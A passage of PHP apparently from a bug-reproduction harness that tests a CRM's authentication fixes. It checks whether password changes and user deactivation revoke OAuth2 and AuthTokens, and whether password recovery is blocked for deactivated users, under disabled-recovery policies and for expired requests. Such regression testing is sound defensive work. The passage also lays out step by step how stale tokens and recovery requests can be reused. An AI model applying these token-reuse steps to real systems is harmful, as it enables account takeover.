    $cleanupSmtp = reproEnableTempSystemSmtp($setupApp, 'noreply-bug27@example.test');
    try {
        $adminSmtpApp = reproBootAuthenticatedApp($smtpCapture['params'], $adminUser, $adminPassword);
        /** @var PasswordService $adminPwdService */
        $adminPwdService = $adminSmtpApp->getInjectableFactory()->create(PasswordService::class);
        $adminPwdService->generateAndSendNewPasswordForUser($genResetUser->getId());
    } finally {
        $cleanupSmtp();
    }

    $genMailDelivered = count(($smtpCapture['getDeliveries'])()) > 0;
    $genBearerAfter = reproTryBearerOAuthLogin($applicationParams, $genAccessToken);
    $genBearerStillWorks = $genBearerAfter['success'];

    $genRefreshAfterResp = reproCallOAuthToken($applicationParams, [
        'grant_type' => 'refresh_token',
        'client_id' => $clientInfo['identifier'],
        'client_secret' => $clientInfo['secret'],
        'refresh_token' => $genRefreshToken,
    ]);
    $genRefreshStillWorks = $genRefreshAfterResp['status'] === 200
        && is_string($genRefreshAfterResp['json']['access_token'] ?? null)
        && $genRefreshAfterResp['json']['access_token'] !== '';

    $genPreCodeAfterResp = reproCallOAuthToken($applicationParams, [
        'grant_type' => 'authorization_code',
        'client_id' => $clientInfo['identifier'],
        'client_secret' => $clientInfo['secret'],
        'redirect_uri' => $clientInfo['redirectUri'],
        'code' => $genPreChangeCode['code'],
        'code_verifier' => $genPreChangeCode['codeVerifier'],
    ]);
    $genPreCodeStillWorks = $genPreCodeAfterResp['status'] === 200
        && is_string($genPreCodeAfterResp['json']['access_token'] ?? null)
        && $genPreCodeAfterResp['json']['access_token'] !== '';

    $countActive = static function (PDO $pdo, string $table, string $userId): int {
        $stmt = $pdo->prepare("SELECT COUNT(*) FROM `{$table}` WHERE user_id = ? AND status = 'Active' AND deleted = 0");
        $stmt->execute([$userId]);

        return (int) $stmt->fetchColumn();
    };

    $selfActiveAccessDb = $countActive($pdo, 'o_auth_access_token', $selfUser->getId());
    $selfActiveRefreshDb = $countActive($pdo, 'o_auth_refresh_token', $selfUser->getId());
    $selfActiveCodeDb = $countActive($pdo, 'o_auth_authorization_code', $selfUser->getId());
    $adminActiveAccessDb = $countActive($pdo, 'o_auth_access_token', $adminResetUser->getId());
    $adminActiveRefreshDb = $countActive($pdo, 'o_auth_refresh_token', $adminResetUser->getId());
    $adminActiveCodeDb = $countActive($pdo, 'o_auth_authorization_code', $adminResetUser->getId());
    $genActiveAccessDb = $countActive($pdo, 'o_auth_access_token', $genResetUser->getId());
    $genActiveRefreshDb = $countActive($pdo, 'o_auth_refresh_token', $genResetUser->getId());
    $genActiveCodeDb = $countActive($pdo, 'o_auth_authorization_code', $genResetUser->getId());

    // Post-change positive control (run after pre-change DB active counts): a freshly minted OAuth2
    // authorization_code -> token exchange -> Bearer login -> refresh_token rotation -> rotated Bearer login
    // AFTER password change MUST succeed (guards against globally broken OAuth2 refresh returning false-FIXED).
    $selfPostChangeFreshOk = false;
    $selfPostRefreshRotatedOk = false;
    /** @var ?User $selfUserReloaded */
    $selfUserReloaded = $em->getRDBRepositoryByClass(User::class)->getById($selfUser->getId());
    if ($selfUserReloaded !== null) {
        $selfPostCode = reproIssueOAuthAuthCode(
            $applicationParams,
            $clientInfo['identifier'],
            $clientInfo['redirectUri'],
            $selfUserName,
            $selfNewPass,
        );
        $selfPostTokenResp = reproCallOAuthToken($applicationParams, [
            'grant_type' => 'authorization_code',
            'client_id' => $clientInfo['identifier'],
            'client_secret' => $clientInfo['secret'],
            'redirect_uri' => $clientInfo['redirectUri'],
            'code' => $selfPostCode['code'],
            'code_verifier' => $selfPostCode['codeVerifier'],
        ]);
        $selfPostAccessToken = is_string($selfPostTokenResp['json']['access_token'] ?? null)
            ? $selfPostTokenResp['json']['access_token']
            : '';
        $selfPostRefreshToken = is_string($selfPostTokenResp['json']['refresh_token'] ?? null)
            ? $selfPostTokenResp['json']['refresh_token']
            : '';
        if (
            $selfPostTokenResp['status'] === 200
            && $selfPostAccessToken !== ''
            && $selfPostRefreshToken !== ''
            && reproTryBearerOAuthLogin($applicationParams, $selfPostAccessToken)['success']
        ) {
            $selfPostRefreshResp = reproCallOAuthToken($applicationParams, [
                'grant_type' => 'refresh_token',
                'client_id' => $clientInfo['identifier'],
                'client_secret' => $clientInfo['secret'],
                'refresh_token' => $selfPostRefreshToken,
            ]);
            $selfPostRotatedAccess = is_string($selfPostRefreshResp['json']['access_token'] ?? null)
                ? $selfPostRefreshResp['json']['access_token']
                : '';
            $selfPostRefreshRotatedOk = $selfPostRefreshResp['status'] === 200
                && $selfPostRotatedAccess !== ''
                && reproTryBearerOAuthLogin($applicationParams, $selfPostRotatedAccess)['success'];
            $selfPostChangeFreshOk = $selfPostRefreshRotatedOk;
        }
    }

    $posOk = $selfAuthTokenBeforeOk
        && $selfBearerBeforeOk
        && $adminBearerBeforeOk
        && $genBearerBeforeOk
        && $genMailDelivered
        && !$selfAuthTokenAfterOk
        && $selfPostChangeFreshOk;

    $anyOAuthSurvived = $selfBearerStillWorks
        || $selfRefreshStillWorks
        || $selfPreCodeStillWorks
        || $adminBearerStillWorks
        || $adminRefreshStillWorks
        || $adminPreCodeStillWorks
        || $genBearerStillWorks
        || $genRefreshStillWorks
        || $genPreCodeStillWorks;

    if (!$posOk) {
        $status = 'ERROR';
    } elseif ($anyOAuthSurvived) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_27_ID,
        'status' => $status,
        'expected' => 'Self-service changePasswordWithCheck(), admin User::update(), and admin '
            . 'generateAndSendNewPasswordForUser() must invalidate existing AuthToken (positive control), '
            . 'reject all pre-existing OAuth2 access tokens, refresh tokens, and unredeemed auth codes, '
            . 'and still allow newly issued post-change OAuth2 tokens and refresh_token rotation (positive controls).',
        'actual' => sprintf(
            'controls(authBefore=%s, selfBearerBefore=%s, adminBearerBefore=%s, genBearerBefore=%s, genMail=%s, authAfter=%s, postFreshOAuthAndRefresh=%s); '
            . 'selfChange[bearerWorks=%s, refreshWorks=%s, preCodeWorks=%s, dbActive=%d/%d/%d]; '
            . 'adminChange[bearerWorks=%s, refreshWorks=%s, preCodeWorks=%s, dbActive=%d/%d/%d]; '
            . 'genReset[bearerWorks=%s, refreshWorks=%s, preCodeWorks=%s, dbActive=%d/%d/%d].',
            $selfAuthTokenBeforeOk ? 'YES' : 'NO',
            $selfBearerBeforeOk ? 'YES' : 'NO',
            $adminBearerBeforeOk ? 'YES' : 'NO',
            $genBearerBeforeOk ? 'YES' : 'NO',
            $genMailDelivered ? 'YES' : 'NO',
            $selfAuthTokenAfterOk ? 'YES' : 'NO',
            $selfPostChangeFreshOk ? 'YES' : 'NO',
            $selfBearerStillWorks ? 'YES' : 'NO',
            $selfRefreshStillWorks ? 'YES' : 'NO',
            $selfPreCodeStillWorks ? 'YES' : 'NO',
            $selfActiveAccessDb,
            $selfActiveRefreshDb,
            $selfActiveCodeDb,
            $adminBearerStillWorks ? 'YES' : 'NO',
            $adminRefreshStillWorks ? 'YES' : 'NO',
            $adminPreCodeStillWorks ? 'YES' : 'NO',
            $adminActiveAccessDb,
            $adminActiveRefreshDb,
            $adminActiveCodeDb,
            $genBearerStillWorks ? 'YES' : 'NO',
            $genRefreshStillWorks ? 'YES' : 'NO',
            $genPreCodeStillWorks ? 'YES' : 'NO',
            $genActiveAccessDb,
            $genActiveRefreshDb,
            $genActiveCodeDb,
        ),
        'evidence' => [
            'selfAuthTokenBeforeOk' => $selfAuthTokenBeforeOk,
            'selfBearerBeforeOk' => $selfBearerBeforeOk,
            'adminBearerBeforeOk' => $adminBearerBeforeOk,
            'genBearerBeforeOk' => $genBearerBeforeOk,
            'genMailDelivered' => $genMailDelivered,
            'selfAuthTokenAfterOk' => $selfAuthTokenAfterOk,
            'selfPostChangeFreshOk' => $selfPostChangeFreshOk,
            'selfPostRefreshRotatedOk' => $selfPostRefreshRotatedOk,
            'selfBearerStillWorks' => $selfBearerStillWorks,
            'selfRefreshStillWorks' => $selfRefreshStillWorks,
            'selfRefreshStatus' => $selfRefreshAfterResp['status'],
            'selfPreCodeStillWorks' => $selfPreCodeStillWorks,
            'selfPreCodeStatus' => $selfPreCodeAfterResp['status'],
            'selfActiveAccessDb' => $selfActiveAccessDb,
            'selfActiveRefreshDb' => $selfActiveRefreshDb,
            'selfActiveCodeDb' => $selfActiveCodeDb,
            'adminBearerStillWorks' => $adminBearerStillWorks,
            'adminRefreshStillWorks' => $adminRefreshStillWorks,
            'adminRefreshStatus' => $adminRefreshAfterResp['status'],
            'adminPreCodeStillWorks' => $adminPreCodeStillWorks,
            'adminPreCodeStatus' => $adminPreCodeAfterResp['status'],
            'adminActiveAccessDb' => $adminActiveAccessDb,
            'adminActiveRefreshDb' => $adminActiveRefreshDb,
            'adminActiveCodeDb' => $adminActiveCodeDb,
            'genBearerStillWorks' => $genBearerStillWorks,
            'genRefreshStillWorks' => $genRefreshStillWorks,
            'genRefreshStatus' => $genRefreshAfterResp['status'],
            'genPreCodeStillWorks' => $genPreCodeStillWorks,
            'genPreCodeStatus' => $genPreCodeAfterResp['status'],
            'genActiveAccessDb' => $genActiveAccessDb,
            'genActiveRefreshDb' => $genActiveRefreshDb,
            'genActiveCodeDb' => $genActiveCodeDb,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-28: User deactivation fails to revoke active AuthTokens / OAuth2 tokens, and
 * OAuth2 refresh_token + authorization_code grants continue minting fresh Active tokens
 * for deactivated users (allowing immediate post-reactivation reuse without re-login).
 *
 * @return array<string, mixed>
 */
function runBug28OAuthRefreshAndDeactivationTokenRetention(
    Application $setupApp,
    ApplicationParams $applicationParams,
    string $adminUser,
    string $adminPassword,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_28_ID];

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    $pdo = $em->getPDO();

    $clientInfo = reproCreateOAuthClient($setupApp, 'bug28');
    $userName = 'repro_bug28_victim';
    $password = 'Bug28Victim!123';

    $victim = reproCreateRegularUserWithRole($setupApp, $userName, $password, [
        Account::ENTITY_TYPE => ['read' => 'all'],
    ]);

    // 1. Mint real AuthToken, OAuth2 access+refresh pair, and an unredeemed OAuth2 authorization_code.
    $preAuthToken = reproIssueAuthToken($applicationParams, $userName, $password);
    $authTokenBeforeOk = reproTryAuthTokenLogin($applicationParams, $userName, $preAuthToken);

    $codeForPair = reproIssueOAuthAuthCode(
        $applicationParams,
        $clientInfo['identifier'],
        $clientInfo['redirectUri'],
        $userName,
        $password,
    );
    $pairResp = reproCallOAuthToken($applicationParams, [
        'grant_type' => 'authorization_code',
        'client_id' => $clientInfo['identifier'],
        'client_secret' => $clientInfo['secret'],
        'redirect_uri' => $clientInfo['redirectUri'],
        'code' => $codeForPair['code'],
        'code_verifier' => $codeForPair['codeVerifier'],
    ]);
    $preAccessToken = is_string($pairResp['json']['access_token'] ?? null) ? $pairResp['json']['access_token'] : '';
    $preRefreshToken = is_string($pairResp['json']['refresh_token'] ?? null) ? $pairResp['json']['refresh_token'] : '';
    if ($preAccessToken === '' || $preRefreshToken === '') {
        throw new RuntimeException(sprintf('BUG-28 setup failed to mint initial OAuth2 pair (status=%d).', $pairResp['status']));
    }

    $bearerBeforeOk = reproTryBearerOAuthLogin($applicationParams, $preAccessToken)['success'];

    $unredeemedCode = reproIssueOAuthAuthCode(
        $applicationParams,
        $clientInfo['identifier'],
        $clientInfo['redirectUri'],
        $userName,
        $password,
    );
    $unredeemedCodeForReactivate = reproIssueOAuthAuthCode(
        $applicationParams,
        $clientInfo['identifier'],
        $clientInfo['redirectUri'],
        $userName,
        $password,
    );

    // 2. Admin deactivates victim via real User service.
    $adminApp = reproBootAuthenticatedApp($applicationParams, $adminUser, $adminPassword);
    /** @var UserService $userService */
    $userService = $adminApp->getContainer()->getByClass(ServiceContainer::class)->get(User::ENTITY_TYPE);
    $userService->update($victim->getId(), (object) [User::FIELD_IS_ACTIVE => false]);

    // Inspect DB token states immediately after deactivation (diagnostic telemetry).
    $stmtAuth = $pdo->prepare('SELECT COUNT(*) FROM auth_token WHERE user_id = ? AND is_active = 1 AND deleted = 0');
    $stmtAuth->execute([$victim->getId()]);
    $authTokenActiveAfterDeactDb = (int) $stmtAuth->fetchColumn();

    $countOAuthActive = static function (PDO $pdo, string $table, string $userId): int {
        $stmt = $pdo->prepare("SELECT COUNT(*) FROM `{$table}` WHERE user_id = ? AND status = 'Active' AND deleted = 0");
        $stmt->execute([$userId]);

        return (int) $stmt->fetchColumn();
    };

    $accessActiveAfterDeactDb = $countOAuthActive($pdo, 'o_auth_access_token', $victim->getId());
    $refreshActiveAfterDeactDb = $countOAuthActive($pdo, 'o_auth_refresh_token', $victim->getId());
    $codeActiveAfterDeactDb = $countOAuthActive($pdo, 'o_auth_authorization_code', $victim->getId());

    // 3. While victim is DEACTIVATED, attempt refresh_token and authorization_code exchanges.
    $refreshWhileInactiveResp = reproCallOAuthToken($applicationParams, [
        'grant_type' => 'refresh_token',
        'client_id' => $clientInfo['identifier'],
        'client_secret' => $clientInfo['secret'],
        'refresh_token' => $preRefreshToken,
    ]);
    $mintedViaRefresh = is_string($refreshWhileInactiveResp['json']['access_token'] ?? null)
        ? $refreshWhileInactiveResp['json']['access_token']
        : '';
    $refreshMintedWhileInactive = $refreshWhileInactiveResp['status'] === 200 && $mintedViaRefresh !== '';

    $codeWhileInactiveResp = reproCallOAuthToken($applicationParams, [
        'grant_type' => 'authorization_code',
        'client_id' => $clientInfo['identifier'],
        'client_secret' => $clientInfo['secret'],
        'redirect_uri' => $clientInfo['redirectUri'],
        'code' => $unredeemedCode['code'],
        'code_verifier' => $unredeemedCode['codeVerifier'],
    ]);
    $mintedViaCode = is_string($codeWhileInactiveResp['json']['access_token'] ?? null)
        ? $codeWhileInactiveResp['json']['access_token']
        : '';
    $codeMintedWhileInactive = $codeWhileInactiveResp['status'] === 200 && $mintedViaCode !== '';

    // 4. Reactivate victim and verify NO pre-deactivation token/code can be reused (while fresh login works).
    $userService->update($victim->getId(), (object) [User::FIELD_IS_ACTIVE => true]);

    $preAuthTokenWorksAfterReactivate = reproTryAuthTokenLogin($applicationParams, $userName, $preAuthToken);
    $preAccessWorksAfterReactivate = reproTryBearerOAuthLogin($applicationParams, $preAccessToken)['success'];
    $mintedAccessWorksAfterReactivate = $mintedViaRefresh !== ''
        && reproTryBearerOAuthLogin($applicationParams, $mintedViaRefresh)['success'];
    $mintedCodeAccessWorksAfterReactivate = $mintedViaCode !== ''
        && reproTryBearerOAuthLogin($applicationParams, $mintedViaCode)['success'];

    $preRefreshAfterReactivateResp = reproCallOAuthToken($applicationParams, [
        'grant_type' => 'refresh_token',
        'client_id' => $clientInfo['identifier'],
        'client_secret' => $clientInfo['secret'],
        'refresh_token' => $preRefreshToken,
    ]);
    $preRefreshWorksAfterReactivate = $preRefreshAfterReactivateResp['status'] === 200
        && is_string($preRefreshAfterReactivateResp['json']['access_token'] ?? null)
        && $preRefreshAfterReactivateResp['json']['access_token'] !== '';

    $preCodeAfterReactivateResp = reproCallOAuthToken($applicationParams, [
        'grant_type' => 'authorization_code',
        'client_id' => $clientInfo['identifier'],
        'client_secret' => $clientInfo['secret'],
        'redirect_uri' => $clientInfo['redirectUri'],
        'code' => $unredeemedCodeForReactivate['code'],
        'code_verifier' => $unredeemedCodeForReactivate['codeVerifier'],
    ]);
    $preCodeWorksAfterReactivate = $preCodeAfterReactivateResp['status'] === 200
        && is_string($preCodeAfterReactivateResp['json']['access_token'] ?? null)
        && $preCodeAfterReactivateResp['json']['access_token'] !== '';

    $freshLoginAfterReactivateOk = false;
    try {
        reproBootAuthenticatedApp($applicationParams, $userName, $password);
        $freshLoginAfterReactivateOk = true;
    } catch (Throwable) {
        $freshLoginAfterReactivateOk = false;
    }

    // Positive control after reactivation: a freshly issued OAuth2 authorization_code -> token pair ->
    // Bearer login -> refresh_token rotation -> rotated Bearer login MUST succeed for the reactivated user
    // (guards against sticky OAuth blocks or globally broken refresh_token passing as false-FIXED).
    $freshOAuthAfterReactivateOk = false;
    $freshRefreshAfterReactivateOk = false;
    /** @var ?User $victimReloaded */
    $victimReloaded = $em->getRDBRepositoryByClass(User::class)->getById($victim->getId());
    if ($victimReloaded !== null) {
        $freshCode = reproIssueOAuthAuthCode(
            $applicationParams,
            $clientInfo['identifier'],
            $clientInfo['redirectUri'],
            $userName,
            $password,
        );
        $freshPairResp = reproCallOAuthToken($applicationParams, [
            'grant_type' => 'authorization_code',
            'client_id' => $clientInfo['identifier'],
            'client_secret' => $clientInfo['secret'],
            'redirect_uri' => $clientInfo['redirectUri'],
            'code' => $freshCode['code'],
            'code_verifier' => $freshCode['codeVerifier'],
        ]);
        $freshAccess = is_string($freshPairResp['json']['access_token'] ?? null)
            ? $freshPairResp['json']['access_token']
            : '';
        $freshRefresh = is_string($freshPairResp['json']['refresh_token'] ?? null)
            ? $freshPairResp['json']['refresh_token']
            : '';
        if (
            $freshPairResp['status'] === 200
            && $freshAccess !== ''
            && $freshRefresh !== ''
            && reproTryBearerOAuthLogin($applicationParams, $freshAccess)['success']
        ) {
            $freshOAuthAfterReactivateOk = true;
            $freshRotResp = reproCallOAuthToken($applicationParams, [
                'grant_type' => 'refresh_token',
                'client_id' => $clientInfo['identifier'],
                'client_secret' => $clientInfo['secret'],
                'refresh_token' => $freshRefresh,
            ]);
            $freshRotAccess = is_string($freshRotResp['json']['access_token'] ?? null)
                ? $freshRotResp['json']['access_token']
                : '';
            $freshRefreshAfterReactivateOk = $freshRotResp['status'] === 200
                && $freshRotAccess !== ''
                && reproTryBearerOAuthLogin($applicationParams, $freshRotAccess)['success'];
        }
    }

    $posOk = $authTokenBeforeOk
        && $bearerBeforeOk
        && $freshLoginAfterReactivateOk
        && $freshOAuthAfterReactivateOk
        && $freshRefreshAfterReactivateOk;
    $anyLeak = $refreshMintedWhileInactive
        || $codeMintedWhileInactive
        || $preAuthTokenWorksAfterReactivate
        || $preAccessWorksAfterReactivate
        || $preRefreshWorksAfterReactivate
        || $preCodeWorksAfterReactivate
        || $mintedAccessWorksAfterReactivate
        || $mintedCodeAccessWorksAfterReactivate;

    if (!$posOk) {
        $status = 'ERROR';
    } elseif ($anyLeak) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_28_ID,
        'status' => $status,
        'expected' => 'Deactivating a user rejects refresh_token and authorization_code exchanges while inactive '
            . 'and prevents reusing any pre-deactivation AuthToken, OAuth2 access/refresh token, or authorization_code '
            . 'after reactivation, while fresh login and newly issued post-reactivation OAuth2 + refresh_token '
            . 'rotation succeed (positive controls).',
        'actual' => sprintf(
            'controls(authBefore=%s, bearerBefore=%s, freshReactivateLogin=%s, freshReactivateOAuth=%s, freshReactivateRefresh=%s); '
            . 'dbActiveAfterDeact[auth=%d, access=%d, refresh=%d, code=%d]; '
            . 'whileInactive[refreshMinted=%s(%d), codeMinted=%s(%d)]; '
            . 'afterReactivate[oldAuth=%s, oldAccess=%s, oldRefresh=%s, oldCode=%s, mintedRefreshAccess=%s, mintedCodeAccess=%s].',
            $authTokenBeforeOk ? 'YES' : 'NO',
            $bearerBeforeOk ? 'YES' : 'NO',
            $freshLoginAfterReactivateOk ? 'YES' : 'NO',
            $freshOAuthAfterReactivateOk ? 'YES' : 'NO',
            $freshRefreshAfterReactivateOk ? 'YES' : 'NO',
            $authTokenActiveAfterDeactDb,
            $accessActiveAfterDeactDb,
            $refreshActiveAfterDeactDb,
            $codeActiveAfterDeactDb,
            $refreshMintedWhileInactive ? 'YES' : 'NO',
            $refreshWhileInactiveResp['status'],
            $codeMintedWhileInactive ? 'YES' : 'NO',
            $codeWhileInactiveResp['status'],
            $preAuthTokenWorksAfterReactivate ? 'YES' : 'NO',
            $preAccessWorksAfterReactivate ? 'YES' : 'NO',
            $preRefreshWorksAfterReactivate ? 'YES' : 'NO',
            $preCodeWorksAfterReactivate ? 'YES' : 'NO',
            $mintedAccessWorksAfterReactivate ? 'YES' : 'NO',
            $mintedCodeAccessWorksAfterReactivate ? 'YES' : 'NO',
        ),
        'evidence' => [
            'authTokenBeforeOk' => $authTokenBeforeOk,
            'bearerBeforeOk' => $bearerBeforeOk,
            'freshLoginAfterReactivateOk' => $freshLoginAfterReactivateOk,
            'freshOAuthAfterReactivateOk' => $freshOAuthAfterReactivateOk,
            'freshRefreshAfterReactivateOk' => $freshRefreshAfterReactivateOk,
            'authTokenActiveAfterDeactDb' => $authTokenActiveAfterDeactDb,
            'accessActiveAfterDeactDb' => $accessActiveAfterDeactDb,
            'refreshActiveAfterDeactDb' => $refreshActiveAfterDeactDb,
            'codeActiveAfterDeactDb' => $codeActiveAfterDeactDb,
            'refreshWhileInactiveStatus' => $refreshWhileInactiveResp['status'],
            'refreshMintedWhileInactive' => $refreshMintedWhileInactive,
            'codeWhileInactiveStatus' => $codeWhileInactiveResp['status'],
            'codeMintedWhileInactive' => $codeMintedWhileInactive,
            'preAuthTokenWorksAfterReactivate' => $preAuthTokenWorksAfterReactivate,
            'preAccessWorksAfterReactivate' => $preAccessWorksAfterReactivate,
            'preRefreshAfterReactivateStatus' => $preRefreshAfterReactivateResp['status'],
            'preRefreshWorksAfterReactivate' => $preRefreshWorksAfterReactivate,
            'preCodeAfterReactivateStatus' => $preCodeAfterReactivateResp['status'],
            'preCodeWorksAfterReactivate' => $preCodeWorksAfterReactivate,
            'mintedAccessWorksAfterReactivate' => $mintedAccessWorksAfterReactivate,
            'mintedCodeAccessWorksAfterReactivate' => $mintedCodeAccessWorksAfterReactivate,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-29: Unauthenticated `Password\Service::changePasswordByRecovery()` overwrites
 * deactivated users' passwords, ignores `passwordRecoveryForInternalUsersDisabled`, and
 * lacks server-side expiration checks on `PasswordChangeRequest`.
 *
 * @return array<string, mixed>
 */
function runBug29PasswordRecoveryAcceptsDeactivatedDisabledExpired(
    Application $setupApp,
    ApplicationParams $applicationParams,
    string $adminUser,
    string $adminPassword,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_29_ID];

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    /** @var Config $config */
    $config = $setupApp->getContainer()->getByClass(Config::class);
    $pdo = $em->getPDO();
    $passwordHash = new PasswordHash($config);
    /** @var PasswordRecoveryService $recoveryService */
    $recoveryService = $setupApp->getInjectableFactory()->create(PasswordRecoveryService::class);

    $posUser = reproCreateRegularUserWithRole($setupApp, 'repro_bug29_pos', 'Bug29PosOld!123', []);
    $deactUser = reproCreateRegularUserWithRole($setupApp, 'repro_bug29_deact', 'Bug29DeactOld!123', []);
    $policyUser = reproCreateRegularUserWithRole($setupApp, 'repro_bug29_policy', 'Bug29PolicyOld!123', []);
    $policyUser->set('emailAddress', 'bug29-policy@example.test');
    $em->saveEntity($policyUser);
    /** @var User $policyAdminUser */
    $policyAdminUser = $em->createEntity(User::ENTITY_TYPE, [
        User::FIELD_USER_NAME => 'repro_bug29_policy_admin',
        'firstName' => 'QA',
        'lastName' => 'Bug29PolicyAdmin',
        'emailAddress' => 'bug29-policy-admin@example.test',
        User::FIELD_PASSWORD => $passwordHash->hash('Bug29PolicyAdminOld!123'),
        User::FIELD_TYPE => User::TYPE_ADMIN,
        User::FIELD_IS_ACTIVE => true,
    ]);
    $expiredUser = reproCreateRegularUserWithRole($setupApp, 'repro_bug29_expired', 'Bug29ExpiredOld!123', []);

    $reqPos = $recoveryService->createRequestForNewUser($posUser);
    $reqDeact = $recoveryService->createRequestForNewUser($deactUser);
    $reqExpired = $recoveryService->createRequestForNewUser($expiredUser);

    // Issue policy-test requests via genuine self-service RecoveryService::request() so origin-aware
    // fixes distinguishing self-service recovery from admin new-user onboarding are tested accurately.
    $smtpCapture29 = reproCreateSmtpCapture($applicationParams);
    $cleanupSmtp29 = reproEnableTempSystemSmtp($setupApp, 'noreply-bug29@example.test', [
        'passwordRecoveryRequestDelay' => 0,
    ]);
    try {
        $reqApp = new Application($smtpCapture29['params']);
        $reqApp->setupSystemUser();
        /** @var PasswordRecoveryService $selfRecoverySvc */
        $selfRecoverySvc = $reqApp->getInjectableFactory()->create(PasswordRecoveryService::class);
        $selfRecoverySvc->request('bug29-policy@example.test', 'repro_bug29_policy', null);
        $selfRecoverySvc->request('bug29-policy-admin@example.test', 'repro_bug29_policy_admin', null);
    } finally {
        $cleanupSmtp29();
    }

    /** @var ?PasswordChangeRequest $reqPolicy */
    $reqPolicy = $em->getRDBRepositoryByClass(PasswordChangeRequest::class)
        ->where([PasswordChangeRequest::ATTR_USER_ID => $policyUser->getId()])
        ->findOne();
    /** @var ?PasswordChangeRequest $reqPolicyAdmin */
    $reqPolicyAdmin = $em->getRDBRepositoryByClass(PasswordChangeRequest::class)
        ->where([PasswordChangeRequest::ATTR_USER_ID => $policyAdminUser->getId()])
        ->findOne();
    if ($reqPolicy === null || $reqPolicyAdmin === null) {
        throw new RuntimeException('BUG-29 setup failed to create self-service PasswordChangeRequest rows.');
    }

    $fetchPasswordHash = static function (PDO $pdo, string $userId): string {
        $stmt = $pdo->prepare('SELECT password FROM user WHERE id = ?');
        $stmt->execute([$userId]);

        return (string) $stmt->fetchColumn();
    };

    $runRecovery = static function (ApplicationParams $params, string $requestId, string $newPassword): ?string {
        $freshApp = new Application($params);
        $freshApp->setupSystemUser();
        /** @var PasswordService $pwdService */
        $pwdService = $freshApp->getInjectableFactory()->create(PasswordService::class);

        try {
            $pwdService->changePasswordByRecovery($requestId, $newPassword);

            return null;
        } catch (Exception $e) {
            // Only accept explicit client rejections (400/403/404); let unexpected 500 EspoError
            // surface as ERROR instead of falsely classifying an internal crash as FIXED.
            if (
                $e instanceof Forbidden
                || $e instanceof NotFound
                || $e instanceof BadRequest
            ) {
                return get_class($e) . ': ' . $e->getMessage();
            }

            throw $e;
        }
    };

    // Positive control: active user, fresh request, recovery enabled.
    $posErr = $runRecovery($applicationParams, $reqPos->getRequestId(), 'Bug29PosNew!789');
    $posNewLoginOk = false;
    if ($posErr === null) {
        try {
            reproBootAuthenticatedApp($applicationParams, 'repro_bug29_pos', 'Bug29PosNew!789');
            $posNewLoginOk = true;
        } catch (Throwable) {
            $posNewLoginOk = false;
        }
    }
    $posOk = $posErr === null && $posNewLoginOk;

    // Scenario A: Deactivated user after recovery request issued.
    $deactHashBefore = $fetchPasswordHash($pdo, $deactUser->getId());
    $adminApp = reproBootAuthenticatedApp($applicationParams, $adminUser, $adminPassword);
    /** @var UserService $userService */
    $userService = $adminApp->getContainer()->getByClass(ServiceContainer::class)->get(User::ENTITY_TYPE);
    $userService->update($deactUser->getId(), (object) [User::FIELD_IS_ACTIVE => false]);

    $deactErr = $runRecovery($applicationParams, $reqDeact->getRequestId(), 'Bug29DeactNew!789');
    $deactHashAfter = $fetchPasswordHash($pdo, $deactUser->getId());
    $deactBlocked = $deactErr !== null;
    $deactHashMutated = $deactHashAfter !== $deactHashBefore;

    // Scenario B1: Policy passwordRecoveryForInternalUsersDisabled = true.
    $policyHashBefore = $fetchPasswordHash($pdo, $policyUser->getId());
    $policyErr = null;
    $restorePolicyCfg = reproSetTempConfig($setupApp, [
        'passwordRecoveryForInternalUsersDisabled' => true,
    ]);
    try {
        $policyErr = $runRecovery($applicationParams, $reqPolicy->getRequestId(), 'Bug29PolicyNew!789');
    } finally {
        $restorePolicyCfg();
    }
    $policyHashAfter = $fetchPasswordHash($pdo, $policyUser->getId());
    $policyBlocked = $policyErr !== null;
    $policyHashMutated = $policyHashAfter !== $policyHashBefore;

    // Scenario B2: Policy passwordRecoveryForAdminDisabled = true.
    $policyAdminHashBefore = $fetchPasswordHash($pdo, $policyAdminUser->getId());
    $policyAdminErr = null;
    $restorePolicyAdminCfg = reproSetTempConfig($setupApp, [
        'passwordRecoveryForAdminDisabled' => true,
    ]);
    try {
        $policyAdminErr = $runRecovery($applicationParams, $reqPolicyAdmin->getRequestId(), 'Bug29PolicyAdminNew!789');
    } finally {
        $restorePolicyAdminCfg();
    }
    $policyAdminHashAfter = $fetchPasswordHash($pdo, $policyAdminUser->getId());
    $policyAdminBlocked = $policyAdminErr !== null;
    $policyAdminHashMutated = $policyAdminHashAfter !== $policyAdminHashBefore;

    // Scenario C: Request aged 10 days past lifetime (cleanup job delayed/paused).
    $expiredHashBefore = $fetchPasswordHash($pdo, $expiredUser->getId());
    $pastCreatedAt = gmdate('Y-m-d H:i:s', time() - 10 * 86400);
    $stmtBackdate = $pdo->prepare('UPDATE password_change_request SET created_at = ? WHERE id = ?');
    $stmtBackdate->execute([$pastCreatedAt, $reqExpired->getId()]);

    // If a hardening fix added an explicit expires_at column, backdate it too so valid fixes pass cleanly.
    $stmtHasExpires = $pdo->query("SHOW COLUMNS FROM `password_change_request` LIKE 'expires_at'");
    $hasExpiresAtCol = $stmtHasExpires !== false && $stmtHasExpires->fetch() !== false;
    if ($hasExpiresAtCol) {
        $pastExpiresAt = gmdate('Y-m-d H:i:s', time() - 86400);
        $stmtExp = $pdo->prepare('UPDATE password_change_request SET expires_at = ? WHERE id = ?');
        $stmtExp->execute([$pastExpiresAt, $reqExpired->getId()]);
    }

    $expiredErr = $runRecovery($applicationParams, $reqExpired->getRequestId(), 'Bug29ExpiredNew!789');
    $expiredHashAfter = $fetchPasswordHash($pdo, $expiredUser->getId());
    $expiredBlocked = $expiredErr !== null;
    $expiredHashMutated = $expiredHashAfter !== $expiredHashBefore;

    $anyBypass = !$deactBlocked
        || $deactHashMutated
        || !$policyBlocked
        || $policyHashMutated
        || !$policyAdminBlocked
        || $policyAdminHashMutated
        || !$expiredBlocked
        || $expiredHashMutated;

    if (!$posOk) {
        $status = 'ERROR';
    } elseif ($anyBypass) {
        $status = 'REPRODUCED';
